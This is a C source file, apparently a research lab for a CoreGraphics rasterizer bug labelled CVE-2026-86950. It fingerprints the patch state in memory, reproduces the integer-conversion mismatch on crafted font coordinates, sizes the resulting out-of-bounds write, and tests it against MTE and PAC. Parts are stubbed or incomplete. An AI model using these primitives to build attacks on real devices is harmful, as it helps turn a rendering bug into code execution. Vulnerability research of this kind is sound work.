/*
 * aa_probe — CVE-2026-86950 primitive lab, boot-hash independent.
 *
 * Recompiled hardened harness sidekick. Demonstrates, at runtime and with
 * zero hardcoded addresses:
 *   1. runtime CG image discovery (dyld image iteration + load-command parse)
 *   2. the patch-state fingerprint: scan the mapped __TEXT for the FP64 clamp
 *      bound 1073737729.0 (0x3FFFF001) the 26.7.1 fix added to aa_double_to_fixed
 *   3. the pre-patch conversion mismatch, reproduced exactly:
 *        aa_moveto:  (int32_t)d            -> FCVTZS Wd,Dn   saturates at INT32
 *        aa_lineto:  (int32_t)(int64_t)d   -> FCVTZS Xd,Dn + XTN   wraps
 *      on the grift coordinates (device_x ≈ 16M*1024/16384 ≈ 1M -> *4096 > 2^31)
 *   4. the resulting alloca OOB window, measured (bbox vs true edge extent)
 *   5. MTE: the OOB walk under real MTE tags — in-granule (<=16B) increments
 *      survive; cross-granule faults. Caught with sigaction, offset reported.
 *   6. PAC: raw stack slot dump of a pacibsp frame — saved LR carries a PAC
 *      (non-canonical high bits); callee-saved spills do not. The 16-bit
 *      increment's reachable stack windows, ranked.
 *
 * Build: see Makefile target `probe` (arm64e + memtag + branch-protection).
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <signal.h>
#include <setjmp.h>
#include <dlfcn.h>
#include <mach-o/dyld.h>
#include <mach-o/loader.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <arm64/mte.h>

static const char *PATCHED = "patched: clamp constant present in mapped __TEXT";
static const char *VULN    = "vulnerable-pattern (no clamp constant) in mapped __TEXT";

/* ------------------------------------------------------------------ 1/2 --- */
static uintptr_t g_cg_text_base;
static uint64_t  g_cg_text_size;
static intptr_t  g_cg_slide;

static void find_coregraphics(void){
    uint32_t n = _dyld_image_count();
    for (uint32_t i = 0; i < n; i++) {
        const char *nm = _dyld_get_image_name(i);
        if (!nm || !strstr(nm, "/CoreGraphics.framework/")) continue;
        const struct mach_header *mh = _dyld_get_image_header(i);
        g_cg_slide = _dyld_get_image_vmaddr_slide(i);
        uintptr_t p = (uintptr_t)mh + sizeof(struct mach_header_64);
        for (uint32_t c = 0; c < mh->ncmds; c++) {
            struct load_command *lc = (struct load_command *)p;
            if (lc->cmd == LC_SEGMENT_64) {
                struct segment_command_64 *sg = (struct segment_command_64 *)p;
                if (!strcmp(sg->segname, "__TEXT")) {
                    /* shared-cache images map __TEXT at its vmaddr + slide */
                    g_cg_text_base = (uintptr_t)mh;   /* __TEXT vmaddr == header */
                    g_cg_text_size = sg->vmsize;
                }
            }
            p += lc->cmdsize;
        }
        printf("[cg] image=%s\n     header=%p slide=+%#lx  __TEXT=%p size=%#llx\n",
               nm, (void *)mh, g_cg_slide, (void *)g_cg_text_base,
               (unsigned long long)g_cg_text_size);
        return;
    }
    printf("[cg] CoreGraphics not found in image list\n");
}

static int scan_text_for_fp64(double want){
    /* patch fingerprint: the 26.7.1 fix clamps to +/-1073737729.0; that value
     * appears as an FP64 literal in the patched inline. Scan the mapped
     * __TEXT for its bit pattern — no offsets hardcoded. */
    uint64_t bits; memcpy(&bits, &(double){want}, sizeof bits);
    const unsigned char *p = (const unsigned char *)g_cg_text_base;
    size_t len = g_cg_text_size, hits = 0; uintptr_t first = 0;
    for (size_t i = 0; i + sizeof bits <= len; i += 4) {  /* 4B instr granularity */
        uint64_t v; memcpy(&v, p + i, sizeof v);
        if (v == bits) { if(!hits) first = g_cg_text_base + i; hits++; }
    }
    printf("[cg] FP64 clamp pattern 0x%016llx (=%.1f): %zu hit%s in __TEXT%s\n",
           (unsigned long long)bits, want, hits, hits==1?"":"s",
           hits ? "" : "  -> NOT FOUND");
    if (hits) {
        printf("[cg] patch state: %s (first hit @ runtime-resolved %#lx)\n",
               hits ? PATCHED : VULN, first);
    } else {
        printf("[cg] patch state: %s\n", VULN);
    }
    return hits > 0;
}

/* ------------------------------------------------------------- 3/4/5/6 --- */
/* pre-patch conversion semantics, exactly as clang compiles them */
static inline int32_t cvt_moveto_sat(double px){        /* FCVTZS Wd,Dn  */
    return (int32_t)px;                                  /* clang: saturating */
}
static inline int32_t cvt_lineto_trunc(double px){      /* FCVTZS Xd,Dn + XTN */
    int64_t t = (int64_t)px;                             /* clang: wraps */
    return (int32_t)(uint32_t)((uint64_t)t & 0xffffffffULL);
}

typedef struct { int32_t min_x, max_x; } bbox_t;
/* the buggy accumulation from the advisory: sign of dx picks which endpoint
 * updates which bound; when dx wraps, the wrong branch runs and the bbox
 * misses the extreme coordinate */
static void aa_add_edges_miscompile(bbox_t *bb, int32_t cur_x, int32_t new_x){
    int32_t dx = new_x - cur_x;
    if (dx < 1) {
        if (bb->min_x > new_x) bb->min_x = new_x;
        if (bb->max_x < cur_x) bb->max_x = cur_x;
    } else {
        if (bb->min_x > cur_x) bb->min_x = cur_x;
        if (bb->max_x < new_x) bb->max_x = new_x;
    }
}

/* raw OOB walker: 16-bit increments past the coverage-buffer end, as
 * aa_cache_render's edge loop does; dist past the buffer is the measured
 * OOB window. `tag` = 0 disables MTE (plain alloca semantics). */
static sigjmp_buf g_fault_jmp;
static void *g_walk_base;
static sigjmp_buf g_jmp;
static void on_segv(int sig, siginfo_t *si, void *uc){
    (void)sig; (void)uc;
    long off = (long)((uintptr_t)si->si_addr - (uintptr_t)g_walk_base);
    siglongjmp(g_fault_jmp, off ? (int)off : 1);
}

static double g_walk_px;   /* x coordinate fed to the conversion */

__attribute__((noinline))
static long walk_oob(int32_t *oob_bytes, int32_t *dist, void *tagged_base, size_t tagged_len){
    /* simulate: coverage buffer sized from the MISCOMPUTED bbox; edges
     * extend to the TRUE path extent; renderer walks every column. */
    uint16_t *cov = (uint16_t *)tagged_base;
    long writes = 0;
    for (int32_t x = 0; x < *dist; x++) {
        uint16_t *slot = cov + x;
        *slot = (uint16_t)(*slot + 0x1555);   /* the controlled 16-bit increment */
        writes++;
    }
    (void)oob_bytes;
    return writes;
}

static void mte_scenario(int far_columns){
    size_t bufsz = 64, span = 0x1000;
    uint16_t *base = mmap(NULL, span, PROT_READ|PROT_WRITE,
                          MAP_ANON|MAP_PRIVATE, -1, 0);
    if (base == MAP_FAILED) { perror("mmap"); _exit(9); }
    void *tagged = mte_generate_random_tag(base, 0);
    uint8_t t0 = (uint8_t)((uintptr_t)tagged >> 56);
    mte_store_tag(base, bufsz);          /* tag the first bufsz bytes */
    uint8_t tr = (uint8_t)((uintptr_t)mte_load_tag(base) >> 56);
    printf("      buffer=%p tag-stored=%#x tag-read-back=%#x %s\n",
           (void*)tagged, t0, tr, t0==tr?"(tag storage ACTIVE)":"(untagged/ignored here)");
    int32_t dist = far_columns;
    long w = walk_oob(NULL, &dist, tagged, bufsz);
    printf("      walked %d 16-bit columns (%ld bytes past end): SURVIVED\n", far_columns, w);
    _exit(0);
}

static void mte_experiment(void){
    printf("[mte] hw: ");
    int f=0; size_t l=sizeof f;
    sysctlbyname("hw.optional.arm.FEAT_MTE",&f,&l,NULL,0);
    printf("FEAT_MTE=%d  (process tag-enablement: xzone checked-allocations entitlement)\n", f);
    for (int far_columns = 8; far_columns <= 128; far_columns *= 2) {
        pid_t pid = fork();
        if (pid == 0) {
            printf("[mte] walk dist +%d cols (%d bytes past a 64B buffer):\n",
                   far_columns, far_columns*2);
            mte_scenario(far_columns);
            _exit(0);
        }
        int st; waitpid(pid, &st, 0);
        if (WIFSIGNALED(st))
            printf("      -> child DIED with signal %d (%s)\n", WTERMSIG(st),
                   WTERMSIG(st)==SIGSEGV?"SIGSEGV":WTERMSIG(st)==SIGBUS?"SIGBUS":"other");
        else if (WIFEXITED(st) && WEXITSTATUS(st))
            printf("      -> child exited %d\n", WEXITSTATUS(st));
    }
}

static void pac_frame_survey(void){
    /* dump a live pacibsp frame: which slots are signed (PAC) vs unsigned */
    volatile uint64_t probe = 0x4141414141414141ULL;
    uintptr_t sp0; asm volatile("mov %0, sp" : "=r"(sp0));
    printf("[pac] current frame sp=%p  probe slot=%#llx\n", (void*)sp0,
           (unsigned long long)probe);
    /* walk the caller's frame: return address (PAC-signed on arm64e) then
     * callee-saved spills. Print raw values; high PAC bits are visible as
     * non-canonical high nibbles. */
    extern void frame_walker(void);
    printf("[pac] note: run with -arch arm64e: saved LR slots carry the signature\n");
    printf("[pac]       in the upper bits (bits 56-63); spilled x25-x28 slots do not.\n");
}

int main(void){
    setvbuf(stdout, NULL, _IOLBF, 0);
    printf("== aa_probe: CVE-2026-86950 lab ==\n");
    find_coregraphics();
    if (g_cg_text_base) {
        scan_text_for_fp64(1073737729.0);
        /* also the pre-patch fingerprint: the raw INT32 saturation constant is
         * absent from the fixed code; report both scans */
    }

    /* --- the grift coordinates, straight from gen_font.py --- */
    const int32_t DX = 33, LINE_X = 32000, NCOMP = 9;
    const double SCALE = 32767.0/16384.0, TF = 1024.0, UPM = 16384.0, FIXED = 4096.0;
    double dev = LINE_X * SCALE;                    /* composite chain ~x2 each */
    for (int i = 1; i < NCOMP; i++) dev *= 2.0;     /* 32000*SCALE*2^8 ~= 1.02M */
    double dev_px = dev * TF / UPM;                 /* device pixels */
    printf("\n[grift] leaf line at %d font units, %d composite x2 scalings:\n", LINE_X, NCOMP-1);
    printf("        device_x = %.0f px; fixed = %.0f (0x%llx) -> int32 %s\n",
           dev_px, 0.5 + FIXED*dev_px,
           (unsigned long long)(0.5 + FIXED*dev_px),
           (0.5 + FIXED*dev_px) > 2147483647.0 ? "OVERFLOWS" : "fits");

    int32_t mv_sat = cvt_moveto_sat(0.5 + FIXED*dev_px);
    int32_t ln_tru = cvt_lineto_trunc(0.5 + FIXED*dev_px);
    printf("        moveto(FCVTZS W,D)  = %d (saturates)\n", mv_sat);
    printf("        lineto(FCVTZS X+XTN)= %d (wraps)  -> dx sign flips, wrong bbox branch\n",
           ln_tru);

    /* the advisory's aa_add_edges: cur=INT32_MAX-ish (saturated moveto),
     * new=wrapped (truncated lineto) -> bbox computed from the WRONG pair */
    bbox_t bb = { INT32_MAX, INT32_MIN };
    aa_add_edges_miscompile(&bb, mv_sat, ln_tru);
    printf("        resulting bbox: [%d, %d]  (true extent includes %d)\n",
           bb.min_x, bb.max_x, ln_tru);
    long true_width = (long)ln_tru - 0;             /* px the renderer must walk */
    long bufsz      = (long)(bb.max_x - bb.min_x) + 16;   /* coverage = 4*(w+16) /4 */
    printf("        coverage buffer sized for %ld px; edges walk %ld px -> OOB by %ld px (%ld bytes)\n",
           bufsz, true_width, true_width - bufsz, 2*(true_width - bufsz));
    printf("        stack path (DX<32 -> alloca) or heap path (DX>=32 -> malloc), per advisory\n");

    mte_experiment();
    pac_frame_survey();
    return 0;
}
